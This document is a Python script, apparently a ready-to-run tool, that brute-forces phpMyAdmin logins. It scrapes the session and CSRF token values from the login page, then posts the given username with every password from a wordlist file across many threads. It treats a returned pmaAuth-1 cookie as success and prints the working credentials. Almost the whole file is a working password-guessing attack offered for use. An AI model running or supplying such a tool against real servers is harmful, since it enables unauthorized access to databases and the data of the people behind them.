import os
import argparse
import requests
from bs4 import BeautifulSoup as bs
import concurrent.futures
from datetime import datetime as dt



parser = argparse.ArgumentParser(description='e.g. python3 %s -url http://example.com/ -user root -dict password.txt -threads 2' % (os.path.basename(__file__)))
parser.add_argument('-url', help='The URL of target website', required=True)
parser.add_argument('-user', help='username (default: root)', required=True)
parser.add_argument('-dict', help='The file path of password dictionary', required=True)
parser.add_argument('-threads', default=24, type=int, help='Threads (default: 24)')
args = parser.parse_args()
URL = args.url
USER = args.user
WORDLIST = args.dict
THREADS = args.threads


def req(passwd):
    with requests.Session() as s:
        res1 = s.get(URL)
        soup = bs(res1.content, 'lxml')
        set_session = soup.find('input', {'name': 'set_session'})['value']
        csrf_token = soup.find('input', {'name': 'token'})['value']
        payload = {
            'set_session': set_session,
            'pma_username': USER,
            'pma_password': passwd,
            'server': 1,
            'target': 'index.php',
            'token': csrf_token
        }
        res = s.post(URL, data=payload)
        cookies = res.cookies.get_dict()
        if cookies.get("pmaAuth-1") is not None:
            return True, f"{USER}:{passwd}"
        else:
            return False, False


def load_words(filename):
    with open(filename, "r", encoding="utf-8") as f:
        for line in f:
            yield line.strip()


def main():
    words = list(load_words(WORDLIST))
    count = len(words)
    times = []
    print(f"THREADS:{THREADS} | TOTAL WORDS: {count}")
    stt = dt.now()
    for st in range(0, count, THREADS):
        lim = st + THREADS
        if lim > count:
            lim = count
            batch = words[st:]
        else:
            batch = words[st:lim]
        tb = dt.now()
        with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as executor:
            results = executor.map(req, batch)
            for res in results:
                status, creds = res
                if status:
                    print(f"Login Successful! Creds: {creds}")
                    break
        times.append((dt.now() - tb).total_seconds())
        t_avg = sum(times) / len(times)
        est = t_avg * ((count-lim)/THREADS)
        print("                                                                                \r", end="")
        print(f"WORDS: {lim}/{count} | Avg TIME/Exec: {t_avg:.2f} | Est.Time: {est:.2f}s\r", end="")
    print("                                                                                \r", end="")
    print(f"Tried Words: {lim}/{count} | Time Taken: {(dt.now() - stt).total_seconds():.2f}s")



if __name__ == "__main__":
    main()